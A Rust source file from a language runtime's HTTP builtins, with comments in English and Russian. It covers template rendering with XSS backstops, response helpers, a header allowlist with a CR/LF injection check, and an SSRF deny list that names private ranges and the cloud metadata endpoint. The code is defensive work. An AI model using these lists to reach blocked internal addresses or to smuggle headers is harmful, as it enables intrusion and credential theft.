// -- HTTP / Date / Weather / Geo builtins -----------------------------------

use crate::interpreter::Value;
use chrono::{Datelike, TimeZone, Timelike};
use std::io::Write;
use std::net::ToSocketAddrs;

use super::core::*;
use super::io::{sandbox_path_ex, sandbox_violation, SandboxMode};
use super::string::escape_html_chars;

// ── Наряд №115: global template registry (Path B — parity TW/VM) ──
// Populated when Declaration::Template is processed; builtin_render reads it.
// Same pattern as GLOBAL_SMART_ROUTER (naryad №4).

use once_cell::sync::Lazy;
use std::collections::HashMap;
use std::sync::Mutex;

#[derive(Clone, Debug)]
pub(crate) struct TemplateEntry {
    pub body: String,
    pub params: Vec<String>,
    /// №695 (ADR-0188 phase 2): the param NAMES used in the recognized
    /// safe form `{{ param | safe }}` — computed by the shared
    /// `template_scan::pipe_scan` at registration. The runtime backstop
    /// reads it: a safe-slot value must be `Value::Html` (the opaque
    /// type), never a plain String (SAFE_PIPE_NOT_HTML, fail-closed).
    pub safe_params: Vec<String>,
    /// №765 (gh#1418, Wave 59 — the audit S-1b): the param NAMES used in
    /// the RAW triple-brace form `{{{ param }}}` — the SAME shared
    /// tokenizer (`template_scan::raw_param_positions`). The runtime
    /// backstop reads it exactly like the safe one: a raw-slot value
    /// must be `Value::Html` too — a plain String in the raw slot is
    /// the fail-closed refusal (the XSS-through-raw-insert class the
    /// audit pinned: without the check the raw slot carried any String
    /// straight into the page). Unreachable from a checked program
    /// (the static raw gate refuses at the call site) — this guards
    /// the ungated dynamics only.
    pub raw_params: Vec<String>,
}

pub(crate) static GLOBAL_TEMPLATES: Lazy<Mutex<HashMap<String, TemplateEntry>>> =
    Lazy::new(|| Mutex::new(HashMap::new()));

/// №695 (ADR-0188 phase 2, gh#1274): the v1 pipe grammar — the safe
/// stage `{{ param | safe }}` — is IMPLEMENTED (the check-time Html
/// typing + the raw insert). What remains forbidden at registration is
/// every UNRECOGNIZED pipe form (an unknown stage, multiple pipes, a
/// pipe in the raw triple-brace form, an expr that is not a declared
/// param): the N9 lesson (gh#1219) — a silent mismatch between the
/// syntax and the runtime is forbidden — the refusal stays LOUD and
/// names the supported forms. The check-time gate
/// (`semantic::safe_pipe_not_html_violations`) refuses EARLIER on both
/// backends (check_program + compile_program); registration is the
/// runtime backstop for the ungated paths.
pub(crate) fn template_pipe_refusal(body: &str, params: &[String]) -> Option<String> {
    let (_, unsupported) = crate::template_scan::pipe_scan(body, params);
    let first = unsupported.first()?;
    Some(format!(
        "template '{{{{ var | safe }}}}' form is the ONLY supported pipe stage (№695) — \
         the tag '{{{{ {} }}}}' is NOT supported; the raw insert is the triple-brace form '{{{{{{ var }}}}}}' (N9, gh#1219)",
        first
    ))
}

/// Register a template body + param names (called from interpreter on
/// Declaration::Template and from the compiler at compile time, №250).
/// Fails LOUD on the unrecognized pipe forms (N9, gh#1219; №695 narrows
/// the refusal to them — the safe stage composes now).
pub(crate) fn register_template(name: &str, body: &str, params: Vec<String>) -> Result<(), String> {
    if let Some(refusal) = template_pipe_refusal(body, &params) {
        return Err(format!("template '{}': {}", name, refusal));
    }
    let (safe_idx, _) = crate::template_scan::pipe_scan(body, &params);
    let safe_params = safe_idx
        .iter()
        .filter_map(|&i| params.get(i).cloned())
        .collect();
    // №765 (the audit S-1b): the raw-slot names — the SAME tokenizer the
    // audit taint layer and the html_label walk read (ONE scan, now FOUR
    // consumers).
    let raw_idx = crate::template_scan::raw_param_positions(body, &params);
    let raw_params = raw_idx
        .iter()
        .filter_map(|&i| params.get(i).cloned())
        .collect();
    if let Ok(mut g) = GLOBAL_TEMPLATES.lock() {
        g.insert(
            name.to_string(),
            TemplateEntry {
                body: body.to_string(),
                params,
                safe_params,
                raw_params,
            },
        );
    }
    Ok(())
}

/// Substitute `{{ key }}` with HTML-escaped values. №695 (ADR-0188
/// phase 2): the recognized safe form `{{ key | safe }}` substitutes the
/// value RAW (no escape) — the check-time gate
/// (`semantic::safe_pipe_not_html_violations`) guarantees the param is
/// declared Html and `builtin_render`'s backstop guarantees the VALUE is
/// `Value::Html`, so the raw slot never carries an untyped String. The
/// spacing variants mirror the existing flat-replace contract (the
/// spaced and the compact forms; exotic spacing stays verbatim — the
/// same honest contract the plain form has always had).
pub(crate) fn render_template_body(
    body: &str,
    vars: &HashMap<String, String>,
    safe_params: &[String],
) -> String {
    let mut result = body.to_string();
    for (key, val) in vars {
        // N9 (gh#1219): the RAW insert — the triple-brace form
        // `{{{ key }}}` (the template_render contract, mirrored here so
        // BOTH engines share one raw mechanism). The raw is
        // safe-by-construction: the parameter values are
        // program-provided (the Html-typed composition or trusted
        // literals), the egress gates still apply downstream.
        result = result.replace(&format!("{{{{{{ {} }}}}}}", key), val);
        result = result.replace(&format!("{{{{{{{}}}}}}}", key), val);
        // №695: the safe stage — the escape-exempt insert. The gate + the
        // backstop own the Html guarantee; render only skips the escape.
        if safe_params.iter().any(|p| p == key) {
            result = result.replace(&format!("{{{{ {} | safe }}}}", key), val);
            result = result.replace(&format!("{{{{{}|safe}}}}", key), val);
            result = result.replace(&format!("{{{{ {}|safe }}}}", key), val);
            result = result.replace(&format!("{{{{{} | safe}}}}", key), val);
        }
        let escaped = escape_html_chars(val);
        // Support both {{key}} and {{ key }} (with spaces)
        result = result.replace(&format!("{{{{{}}}}}", key), &escaped);
        result = result.replace(&format!("{{{{ {} }}}}", key), &escaped);
    }
    result
}

// ── Phase 6.1 — HTTP server stubs ───────────────────────────

pub(crate) fn builtin_respond(args: &[Value]) -> Result<Value, String> {
    // Two forms: respond("200 OK") or respond("200", "body text")
    let (status, body) = if args.len() >= 2 {
        let status_str = expect_string_arg("respond", args, 0)?;
        let status = status_str.parse::<u16>().unwrap_or(200);
        let body = match &args[1] {
            Value::String(s) => s.clone(),
            other => format!("{}", other),
        };
        (status, body)
    } else {
        let status_body = expect_string_arg("respond", args, 0)?;
        parse_status_line(&status_body)
    };
    // №874 (ADR-0207 §2.5): the fail-closed egress gate — no live
    // boundary record, no response value (the server would have
    // nothing pinned at the boundary).
    let manifest = crate::provenance::gate_emit("respond", body.as_bytes())?;
    // №1148 (ADR-0243 §2): the HTTP-channel label — the record-digest
    // binding + the keyed signature under the attest key surface. The
    // gated respond path is refuse-capable: a malformed-key defect
    // propagates (the №1134 posture), never a silent unlabeled pass.
    let headers = crate::provenance::provenance_headers(&manifest, body.as_bytes())?;
    Ok(Value::HttpResponse {
        status,
        body,
        content_type: None,
        headers,
    })
}

// ── Issue #892 — the respond_html contract restored ────────────────────
// The 0.27.x regression: the registry spec demanded 2 args while the whole
// FOSVED office corpus calls the 1-arg form (→ 500 "requires an argument at
// position 1"), and the 2-arg form treated the first argument as an HTTP
// status, silently dropping the office's (title, body) title and serving
// the body as text/plain (the axum default for a bare String body — the
// old doc comment claimed "the server sets Content-Type", it never did).
//
// The restored contract (all forms carry `text/html; charset=utf-8`):
//   1. `respond_html(html)` — the office corpus form: the whole argument
//      is the body, status 200 (the №493 respond(<body>) precedent).
//   2. `respond_html(status, html)` — the REFERENCE.md documented form:
//      when the first argument's first whitespace-separated token parses
//      as a u16 in 100..=599 ("200", "404 Not Found"), it is the status
//      and the second argument is the body VERBATIM (no wrapping).
//   3. `respond_html(title, body)` — the office (title, body) shape: when
//      the first argument is not a status, it is a heading fragment —
//      both arguments land in a full HTML document (the title is rendered
//      at the top of <body> verbatim AND tag-stripped into <head><title>;
//      it is not dropped).
// Status-vs-title precedence is documented: a bare numeric title inside
// 100..=599 ("404") reads as the legacy status form — the documented
// contract wins over the pathological title.
const RESPOND_HTML_CT: &str = "text/html; charset=utf-8";

/// True when the string opens with a valid HTTP status token ("200",
/// "200 OK", "404 Not Found") — the documented respond_html(status, html)
/// first argument. "2001" (out of range) and "<h1>T</h1>" are not statuses.
fn looks_like_http_status(s: &str) -> bool {
    match s.split_whitespace().next() {
        Some(tok) => tok
            .parse::<u16>()
            .map(|code| (100..=599).contains(&code))
            .unwrap_or(false),
        None => false,
    }
}

/// Strip HTML tags for the <head><title> text of the (title, body) document
/// form ("<h1>Заголовок</h1>" → "Заголовок"). Entities are left as-is — the
/// title fragment is authored HTML, not untrusted input (escape happens in
/// render/escape_html when the author needs it).
fn strip_html_tags_for_title(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut in_tag = false;
    for ch in s.chars() {
        match ch {
            '<' => in_tag = true,
            '>' => in_tag = false,
            c if !in_tag => out.push(c),
            _ => {}
        }
    }
    out.trim().to_string()
}

/// Full HTML document for the (title, body) form: the title lands both in
/// <head><title> (tag-stripped, escaped) and at the top of <body> verbatim.
fn build_html_document(title: &str, body: &str) -> String {
    let plain_title = crate::builtins::string::escape_html_chars(&strip_html_tags_for_title(title));
    format!(
        "<!DOCTYPE html>\n<html>\n<head>\n<meta charset=\"utf-8\">\n<title>{}</title>\n</head>\n<body>\n{}\n{}\n</body>\n</html>\n",
        plain_title, title, body
    )
}

/// respond_html — issue #892 contract (see the block comment above).
/// In server context, value_to_response converts HttpResponse to an Axum
/// response honoring the value's content_type (text/html — not the axum
/// String default text/plain that broke the office pages).
///
/// №565 (gh#927; the audit 02.10 §7.2 W-3): the TWO-ARGUMENT form is
/// DEPRECATED — its sense depends on the CONTENT of the first argument
/// (a first token 100..=599 reads as a status, anything else reads as a
/// document title: `respond_html("200 reasons to join", body)` served
/// HTTP 200 and silently dropped the title; a DB- or LLM-sourced string
/// decided the response's meaning). One release carries the deprecation
/// with a semantic-analysis WARNING when the first argument is not a
/// string literal (the semantic.rs pass); migrate NOW:
///   - respond_html(status, html)  → respond_html_status(status, html)
///   - respond_html(title, body)   → respond_html_doc(title, body)
///
/// The 1-argument form is the UNCHANGED SSOT contract (gh#899).
///
/// №1148 (ADR-0243 §2): the html family labels its egress through
/// `html_response_labelled` — the boundary crossing is recorded BESIDE
/// the side effect (`emit`, №873 — this family never refused on
/// provenance and does not start: the semantics are unchanged, a failed
/// record is a LOUD stderr note and the response ships without the
/// label headers). The label cannot be forged from a route: the N7
/// `set_header` allowlist does not carry the kernel label names.
fn html_response_labelled(status: u16, body: String) -> Value {
    let headers = match crate::provenance::emit("respond", body.as_bytes()) {
        Ok(m) => match crate::provenance::provenance_headers(&m, body.as_bytes()) {
            Ok(h) => h,
            Err(e) => {
                eprintln!(
                    "[PROVENANCE] respond_html: the keyed signature refused ({e}) — \
                     the response ships without the label headers (the html family \
                     never refuses on provenance, №1148)"
                );
                Vec::new()
            }
        },
        Err(e) => {
            eprintln!(
                "[PROVENANCE] respond_html: the boundary record failed ({e}) — \
                 the response ships without the label headers (the html family \
                 never refuses on provenance, №1148)"
            );
            Vec::new()
        }
    };
    Value::HttpResponse {
        status,
        body,
        content_type: Some(RESPOND_HTML_CT.to_string()),
        headers,
    }
}

pub(crate) fn builtin_respond_html(args: &[Value]) -> Result<Value, String> {
    match args.len() {
        0 => Err("respond_html() requires an argument at position 0".to_string()),
        1 => {
            let html = expect_string_arg("respond_html", args, 0)?;
            Ok(html_response_labelled(200, html))
        }
        _ => {
            let first = expect_string_arg("respond_html", args, 0)?;
            let html = expect_string_arg("respond_html", args, 1)?;
            if looks_like_http_status(&first) {
                // Form 2: the legacy documented (status, html) — body verbatim.
                // DEPRECATED since №565 — migrate to respond_html_status.
                let status = first
                    .split_whitespace()
                    .next()
                    .and_then(|tok| tok.parse::<u16>().ok())
                    .unwrap_or(200);
                Ok(html_response_labelled(status, html))
            } else {
                // Form 3: the office (title, body) — full HTML document.
                // DEPRECATED since №565 — migrate to respond_html_doc.
                Ok(html_response_labelled(
                    200,
                    build_html_document(&first, &html),
                ))
            }
        }
    }
}

/// `respond_html_status(status, body)` — the EXPLICIT status form (№565,
/// gh#927; the audit 02.10 §7.2 W-3): the sense lives in the NAME, not in
/// the shape of the first argument (the audit's example:
/// `respond_html("200 причин выбрать нас", body)` read "200" as a status
/// and silently dropped the title — meaning decided by data). Body
/// verbatim; the status must be HONEST — a new surface carries no legacy
/// debt, so instead of the legacy silent `unwrap_or(200)` a non-parsing
/// status is a LOUD argument error (the №514 rule):
///   - a String whose FIRST token parses as an HTTP status code in
///     100..=599 ("404", "404 Not Found") — the documented spelling, or
///   - a whole-number Float in 100..=599 (the language's number shape).
///
/// The response carries text/html; charset=utf-8 (the №892 contract —
/// value_to_response honors it on the wire; the HTML egress gates —
/// LLM-output, open-redirect, secret-leak, recall-taint — treat this
/// name EXACTLY like respond_html: the explicit name is not a bypass).
pub(crate) fn builtin_respond_html_status(args: &[Value]) -> Result<Value, String> {
    if args.len() != 2 {
        return Err(format!(
            "respond_html_status() requires exactly 2 arguments (status, body), got {}",
            args.len()
        ));
    }
    let status: u16 = match &args[0] {
        Value::String(s) => s
            .split_whitespace()
            .next()
            .and_then(|tok| tok.parse::<u16>().ok())
            .filter(|code| (100..=599).contains(code))
            .ok_or_else(|| {
                format!(
                    "respond_html_status() status must open with an HTTP status code in 100..=599 (\"404\", \"404 Not Found\"), got {:?}",
                    s
                )
            })?,
        Value::Float(f) if f.fract() == 0.0 && (100.0..=599.0).contains(f) => *f as u16,
        other => {
            return Err(format!(
                "respond_html_status() status must be String (\"404 Not Found\") or a whole number 100..=599, got {}",
                other.type_name()
            ))
        }
    };
    let body = expect_string_arg("respond_html_status", args, 1)?;
    Ok(html_response_labelled(status, body))
}

/// `respond_html_doc(title, body)` — the EXPLICIT document form (№565):
/// the first argument is a TITLE — never read as a status, never
/// dropped, whatever string arrives from a DB or an LLM. The same
/// document shape as the office (title, body) form (№892): the title
/// lands tag-stripped + escaped in <head><title> and verbatim at the
/// top of <body>. Status 200, text/html; charset=utf-8 (the №892
/// contract). The HTML egress gates treat this name EXACTLY like
/// respond_html (the explicit name is not a bypass).
pub(crate) fn builtin_respond_html_doc(args: &[Value]) -> Result<Value, String> {
    if args.len() != 2 {
        return Err(format!(
            "respond_html_doc() requires exactly 2 arguments (title, body), got {}",
            args.len()
        ));
    }
    let title = expect_string_arg("respond_html_doc", args, 0)?;
    let body = expect_string_arg("respond_html_doc", args, 1)?;
    Ok(html_response_labelled(
        200,
        build_html_document(&title, &body),
    ))
}

// ── N7 (gh#1217): the application response headers ─────────────────────

/// The set_header allowlist (the naryad's contract): the five APPLICATION
/// headers a route may set. The protective headers (CSP, XCTO, HSTS) are
/// the `security_headers` middleware's duty (N8) — they cannot be
/// overridden from the route, and no other name passes. The names are
/// matched case-INSENSITIVELY and stored in the canonical spelling.
pub(crate) const SET_HEADER_ALLOWLIST: &[&str] = &[
    "Cache-Control",
    "ETag",
    "Content-Type",
    "Location",
    "Content-Disposition",
];

/// The canonical spelling for an allowlisted header name (case-insensitive).
pub(crate) fn canonical_header_name(name: &str) -> Option<&'static str> {
    SET_HEADER_ALLOWLIST
        .iter()
        .find(|c| c.eq_ignore_ascii_case(name))
        .copied()
}

/// The CR/LF (and NUL) injection check: a header name or value carrying
/// any of them can split/smuggle response headers — refused LOUDLY with
/// the typed stamp, on both backends.
pub(crate) fn header_value_is_injection(s: &str) -> bool {
    s.bytes().any(|b| b == b'\r' || b == b'\n' || b == 0)
}

/// `set_header(resp, name, value) -> HttpResponse` (N7, gh#1217) — the
/// APPLICATION response headers. The pure value transform: it takes the
/// response value, attaches the allowlisted header and returns the new
/// response (the route returns it; the server applies the set at the
/// conversion boundary). `set` semantics: the same name (case-insensitive)
/// is REPLACED, the other headers keep their order.
///
/// The gates (both backends, both layers):
///   - the name must be allowlisted (case-insensitive) — else the typed
///     [HTTP_HEADER_NOT_ALLOWED] refusal;
///   - the name and the value must be CR/LF/NUL-free — else the typed
///     [HTTP_HEADER_INJECTION] refusal;
///   - the VALUE must not carry UserInput taint — the static Category-A
///     lane (audit.rs::check_set_header) refuses it at compile time; the
///     taint never reaches the runtime channel.
pub(crate) fn builtin_set_header(args: &[Value]) -> Result<Value, String> {
    if args.len() != 3 {
        return Err(format!(
            "set_header() requires exactly 3 arguments (response, name, value), got {}",
            args.len()
        ));
    }
    let (status, body, content_type, mut headers) = match &args[0] {
        Value::HttpResponse {
            status,
            body,
            content_type,
            headers,
        } => (*status, body.clone(), content_type.clone(), headers.clone()),
        other => {
            return Err(format!(
                "set_header() expected an HttpResponse as the first argument, got {}",
                other.type_name()
            ))
        }
    };
    let name = expect_string_arg("set_header", args, 1)?;
    let value = expect_string_arg("set_header", args, 2)?;

    // The injection gate FIRST (a smuggled name must not leak the
    // allowlist's verdict wording).
    if header_value_is_injection(&name) || header_value_is_injection(&value) {
        return Err(format!(
            "[{}] set_header(): the header name or value carries CR/LF/NUL — \
             the response-splitting vector is refused loudly",
            crate::interpreter::values::CODE_HTTP_HEADER_INJECTION
        ));
    }
    // The allowlist gate.
    let Some(canonical) = canonical_header_name(&name) else {
        return Err(format!(
            "[{}] set_header(): {:?} is not an application header — the \
             allowlist is {:?}; the protective headers (CSP, XCTO, HSTS) \
             are the middleware's duty (N8)",
            crate::interpreter::values::CODE_HTTP_HEADER_NOT_ALLOWED,
            name,
            SET_HEADER_ALLOWLIST
        ));
    };

    // `set` semantics: replace the same name case-insensitively, keep
    // the order of the others.
    if let Some(slot) = headers
        .iter_mut()
        .find(|(k, _)| k.eq_ignore_ascii_case(canonical))
    {
        slot.1 = value;
    } else {
        headers.push((canonical.to_string(), value));
    }
    Ok(Value::HttpResponse {
        status,
        body,
        content_type,
        headers,
    })
}

pub(crate) fn builtin_form_data(args: &[Value]) -> Result<Value, String> {
    let _ = args; // no args needed
                  // In non-server context, return empty form data struct
    Ok(Value::Struct {
        type_name: "FormData".to_string(),
        fields: std::collections::HashMap::new(),
    })
}

/// `json_body()` / `request_body()` — raw body of the current route request,
/// parsed as JSON into a `Dict` Struct; `request_body` is the explicit-name
/// alias. Result carries `UserInput` taint (untrusted request data).
pub(crate) fn builtin_json_body(args: &[Value]) -> Result<Value, String> {
    let _ = args; // no args needed
                  // In non-server context, return empty json body struct
    Ok(Value::Struct {
        type_name: "JsonBody".to_string(),
        fields: std::collections::HashMap::new(),
    })
}

/// query_param(name) — stub that returns empty string.
/// Real implementation is handled in interpreter.rs FnCall dispatch
/// (needs access to server_query_params HashMap on the interpreter).
pub(crate) fn builtin_query_param(args: &[Value]) -> Result<Value, String> {
    let _name = if args.is_empty() {
        return Err("query_param() requires 1 argument (param name)".to_string());
    } else {
        match &args[0] {
            Value::String(s) => s.clone(),
            other => {
                return Err(format!(
                    "query_param() expected String, got {}",
                    other.type_name()
                ))
            }
        }
    };
    // Stub — real implementation is special-cased in interpreter FnCall dispatch
    Ok(Value::String(String::new()))
}

/// `request_header(name)` — stub that returns empty string (N2, gh#1211).
/// Real implementation is special-cased in the TW FnCall dispatch and the
/// VM (needs the per-request HeaderMap — same pattern as `query_param`).
/// The stub answers the empty string: on any lane that reaches the
/// registry directly the per-request context is absent, and the lookup
/// degrades to "" (the query_param №40 parity contract — a webhook
/// secret check fails closed off the server).
pub(crate) fn builtin_request_header(args: &[Value]) -> Result<Value, String> {
    let _name = if args.is_empty() {
        return Err("request_header() requires 1 argument (header name)".to_string());
    } else {
        match &args[0] {
            Value::String(s) => s.clone(),
            other => {
                return Err(format!(
                    "request_header() expected String, got {}",
                    other.type_name()
                ))
            }
        }
    };
    // Stub — real implementation is special-cased in the FnCall dispatch
    // (both backends) and reads the injected per-request HeaderMap.
    Ok(Value::String(String::new()))
}

/// `server_path_param(name)` — stub that returns empty string (Наряд №283).
/// Real implementation is handled in interpreter.rs and vm.rs FnCall
/// dispatch (needs access to server_path_params HashMap on the runtime
/// context — same pattern as `query_param`). Returns empty string when
/// no templated route matched (static route, or no server context).
pub(crate) fn builtin_server_path_param(args: &[Value]) -> Result<Value, String> {
    let _name = if args.is_empty() {
        return Err("server_path_param() requires 1 argument (param name)".to_string());
    } else {
        match &args[0] {
            Value::String(s) => s.clone(),
            other => {
                return Err(format!(
                    "server_path_param() expected String, got {}",
                    other.type_name()
                ))
            }
        }
    };
    // Stub — real implementation is special-cased in FnCall dispatch.
    Ok(Value::String(String::new()))
}

pub(crate) fn builtin_render(args: &[Value]) -> Result<Value, String> {
    // render(TemplateName, arg1, arg2, ...) — positional args map to template params.
    // Наряд №115: real body substitution via GLOBAL_TEMPLATES (not stub markup).
    if args.is_empty() {
        return Err("render() requires a template name".to_string());
    }
    let template_name = expect_string_arg("render", args, 0)?;

    let entry = {
        let g = GLOBAL_TEMPLATES
            .lock()
            .map_err(|e| format!("template registry lock poisoned: {}", e))?;
        g.get(&template_name).cloned()
    };
    let entry = entry.ok_or_else(|| {
        format!(
            "render(): unknown template '{}' — declare it with `template {}(...) -> Html {{ ... }}`",
            template_name, template_name
        )
    })?;

    // Map positional args (after name) to param names
    let values = &args[1..];
    if values.len() != entry.params.len() {
        return Err(format!(
            "render('{}'): expected {} argument(s) for params {:?}, got {}",
            template_name,
            entry.params.len(),
            entry.params,
            values.len()
        ));
    }

    let mut vars = HashMap::new();
    for (param, val) in entry.params.iter().zip(values.iter()) {
        // №695 (ADR-0188 phase 2): the RUNTIME BACKSTOP for the safe
        // slots (the dual protection — the static gate is not weakened).
        // A safe-slot value must be the opaque Html (produced by an
        // explicit Html producer); a plain String in the safe slot is the
        // fail-closed refusal — the same posture №685 landed for the
        // raw-insert form. Unreachable from a checked program (the
        // implicit String→Html coercion refuses at the call site), so
        // this guards the ungated dynamics only.
        if entry.safe_params.iter().any(|p| p == param) && !matches!(val, Value::Html(_)) {
            return Err(format!(
                "render('{}'): parameter '{}' is used in the safe insert '{{{{ {} | safe }}}}' \
                 but the value is not Html ({}: {}) — build it with an explicit Html producer \
                 (SAFE_PIPE_NOT_HTML, №695)",
                template_name,
                param,
                param,
                val.type_name(),
                val
            ));
        }
        // №765 (gh#1418, Wave 59 — the audit S-1b): the SAME backstop for
        // the RAW slots — the triple-brace form substitutes verbatim (no
        // escape), so a plain String here IS the XSS surface the audit
        // pinned (the let-form: render(...) bound to a variable, the
        // result reaching respond_html unchecked). A raw-slot value must
        // be the opaque Html; the refusal names the slot and the fact.
        if entry.raw_params.iter().any(|p| p == param) && !matches!(val, Value::Html(_)) {
            return Err(format!(
                "render('{}'): parameter '{}' is used in the raw insert '{{{{{{ {} }}}}}}' \
                 but the value is not Html ({}: {}) — build it with an explicit Html producer \
                 (RAW_SLOT_NOT_HTML, №765)",
                template_name,
                param,
                param,
                val.type_name(),
                val
            ));
        }
        let s = match val {
            Value::String(s) => s.clone(),
            Value::Html(h) => h.clone(), // allow Html for composition (still escaped unless |safe)
            other => format!("{}", other),
        };
        vars.insert(param.clone(), s);
    }

    let html = render_template_body(&entry.body, &vars, &entry.safe_params);
    // Наряд №173b: trim leading/trailing whitespace from template output.
    // Template bodies in .mlog source start with a newline after the `{`:
    //   template Foo(x: String) -> Html {
    //   <p>{{ x }}</p>
    //   }
    // That newline leaks into the output. Trim it so the rendered HTML
    // matches the expected golden output exactly.
    Ok(Value::Html(html.trim().to_string()))
}

pub(crate) fn parse_status_line(status_body: &str) -> (u16, String) {
    // Narjad №493, anchors 2-3: the previous shape unconditionally
    // split the string on the first space, treated the first token as
    // a candidate HTTP status, and returned the rest as the body —
    // defaulting the body to the empty string when there was no space.
    // That broke the one-arg `respond(<body>)` form for ANY body that
    // either had no space (single-token bodies like `respond("Fosved")`
    // → body came back empty, anchor 3) or whose first token was not a
    // valid HTTP status (multi-token bodies like
    // `respond("Got: hello from 12345")` → "Got:" was eaten as a
    // non-numeric status attempt, anchor 2).
    //
    // The fix splits only when the first whitespace-separated token
    // parses as a u16 inside the valid HTTP status range (100..=599);
    // otherwise the entire string is the body and the status defaults
    // to 200. The legacy `respond("200 OK")` and `respond("404 Not Found")`
    // forms still split the same way; the `respond("Fosved")`,
    // `respond("Got: hello from 12345")` and `respond("alpha")` forms
    // now return the full string as the body.
    let parts: Vec<&str> = status_body.splitn(2, ' ').collect();
    if parts.len() > 1 {
        if let Ok(status) = parts[0].parse::<u16>() {
            if (100..=599).contains(&status) {
                return (status, parts[1].to_string());
            }
        }
    }
    (200, status_body.to_string())
}

// ── Наряд №71 — Retry helpers for HTTP builtins ────────────────────────

/// Configuration for HTTP retry behaviour. Parsed from an optional Struct arg.
/// {max_retries: 3.0, base_delay: 1.0}
struct RetryConfig {
    max_retries: u32,
    base_delay_secs: f64,
}

impl Default for RetryConfig {
    fn default() -> Self {
        Self {
            max_retries: 3,
            base_delay_secs: 1.0,
        }
    }
}

/// Try to extract a RetryConfig from the last argument if it's a Struct
/// with a "max_retries" or "base_delay" field. Returns None if the last
/// arg is not a Struct or doesn't look like retry config.
fn parse_retry_config(args: &[Value]) -> Option<RetryConfig> {
    let last = args.last()?;
    match last {
        Value::Struct { fields, .. } => {
            let mut has_retry_field = false;
            let mut cfg = RetryConfig::default();
            for (key, val) in fields {
                match key.as_str() {
                    "max_retries" => {
                        if let Value::Float(f) = val {
                            cfg.max_retries = (*f).clamp(0.0, 10.0) as u32;
                            has_retry_field = true;
                        }
                    }
                    "base_delay" => {
                        if let Value::Float(f) = val {
                            cfg.base_delay_secs = (*f).clamp(0.1, 30.0);
                            has_retry_field = true;
                        }
                    }
                    _ => {}
                }
            }
            if has_retry_field {
                Some(cfg)
            } else {
                None
            }
        }
        _ => None,
    }
}

/// Check if an HTTP status code warrants a retry.
/// Retries on 429 (rate limit) and 5xx (server error).
/// Does NOT retry on other 4xx (client errors) — those are fatal.
fn should_retry_http(status: u16) -> bool {
    status == 429 || (500..600).contains(&status)
}

// ── НАРЯД №130: SSRF guard for http_get / http_post / http_post_multipart ──
// Наряд №261: классы блокировки расширены (IPv4-mapped IPv6, unspecified,
// CGNAT 100.64/10, benchmark 198.18/15), redirect-политика — none(), и
// http_download больше не идёт мимо гейта (все ЧЕТЫРЕ эгресс-билтина
// гейтятся одинаково).

/// Check whether a resolved IP address is blocked by the SSRF guard.
/// Blocks: loopback, link-local, private networks, cloud metadata endpoint,
/// IPv6 Unique Local Addresses (fc00::/7, НАРЯД №150) — and, since НАРЯД
/// №261: IPv4-mapped IPv6 (unwrapped and re-checked via the V4 branch),
/// unspecified addresses (0.0.0.0 / ::), CGNAT 100.64.0.0/10 (RFC 6598)
/// and benchmark 198.18.0.0/15 (RFC 2544).
pub fn is_blocked_address(ip: &std::net::IpAddr) -> bool {
    match ip {
        std::net::IpAddr::V4(v4) => {
            v4.is_loopback()
                || v4.is_link_local()
                || v4.is_private()
                // Наряд №261: unspecified (0.0.0.0) — «любой адрес»; на хосте
                // он адресует внутрь самого себя, исходящий запрос к нему
                // легитимным не является.
                || v4.is_unspecified()
                // Cloud metadata endpoints (AWS/GCP/Azure) — explicitly blocked
                || *v4 == std::net::Ipv4Addr::new(169, 254, 169, 254)
                // Наряд №261: CGNAT 100.64.0.0/10 (RFC 6598) — shared address
                // space carrier/NAT-инфраструктуры; до №261 проходил как
                // «публичный». std-хелпера нет — явный диапазон
                // 100.64.0.0 — 100.127.255.255.
                || v4_in_range(v4, [100, 64, 0, 0], [100, 127, 255, 255])
                // Наряд №261: benchmark 198.18.0.0/15 (RFC 2544) — в интернете
                // не маршрутизируется, типично внутренние стенды/перехват;
                // диапазон 198.18.0.0 — 198.19.255.255.
                || v4_in_range(v4, [198, 18, 0, 0], [198, 19, 255, 255])
        }
        std::net::IpAddr::V6(v6) => {
            // Наряд №261: IPv4-mapped IPv6 (::ffff:a.b.c.d) разворачивается
            // и проверяется V4-веткой — раньше ::ffff:169.254.169.254
            // (metadata) и ::ffff:10.0.0.5 (private) обходили гейт через
            // V6-путь, который mapped-адресов не видел.
            if let Some(v4) = v6.to_ipv4_mapped() {
                return is_blocked_address(&std::net::IpAddr::V4(v4));
            }
            // №811 (B3): NAT64 64:ff9b::/96 (RFC 6052) — последние 32 бита
            // несут IPv4-адрес; разворачивается и проверяется V4-веткой,
            // как и mapped-форма. Иначе 64:ff9b::a00:1 (= 10.0.0.1 через
            // NAT64-шлюз) обходил гейт как «публичный» V6.
            if v6.segments()[0] == 0x0064
                && v6.segments()[1] == 0xff9b
                && v6.segments()[2..6] == [0, 0, 0, 0]
            {
                let v4 = std::net::Ipv4Addr::new(
                    (v6.segments()[6] >> 8) as u8,
                    (v6.segments()[6] & 0xff) as u8,
                    (v6.segments()[7] >> 8) as u8,
                    (v6.segments()[7] & 0xff) as u8,
                );
                return is_blocked_address(&std::net::IpAddr::V4(v4));
            }
            // №811 (B3): IPv4-compatible ::a.b.c.d (шесть нулевых групп +
            // встроенный IPv4) — legacy-форма того же трюка; разворачивается
            // и проверяется V4-веткой. (Совпадает с ::/128 и ::1 — те
            // отсеются разворотом: ::a.b.c.d с a.b.c.d = 0.0.0.0/127.0.0.1.)
            if v6.segments()[0..6] == [0, 0, 0, 0, 0, 0] && v6.segments()[6] != 0 {
                let v4 = std::net::Ipv4Addr::new(
                    (v6.segments()[6] >> 8) as u8,
                    (v6.segments()[6] & 0xff) as u8,
                    (v6.segments()[7] >> 8) as u8,
                    (v6.segments()[7] & 0xff) as u8,
                );
                return is_blocked_address(&std::net::IpAddr::V4(v4));
            }
            // №811 (B3): documentation range 2001:db8::/32 (RFC 3849) —
            // не маршрутизируется в интернете; SSRF-целей там нет, выход
            // наружу на зарезервированный диапазон — всегда конфигурация
            // против себя. Документировано в task 1 (блокировать).
            if v6.segments()[0] == 0x2001 && v6.segments()[1] == 0x0db8 {
                return true;
            }
            v6.is_loopback()
                || v6.is_unicast_link_local()
                || v6.is_unique_local()
                // Наряд №261: unspecified (::) — V6-аналог 0.0.0.0.
                || v6.is_unspecified()
        }
    }
}

/// Наряд №261: инклюзивная проверка диапазона IPv4 по октетам —
/// лексикографическое сравнение [u8; 4] эквивалентно числовому порядку.
/// std не даёт хелперов для CGNAT 100.64/10 и benchmark 198.18/15.
fn v4_in_range(ip: &std::net::Ipv4Addr, lo: [u8; 4], hi: [u8; 4]) -> bool {
    let o = ip.octets();
    o >= lo && o <= hi
}

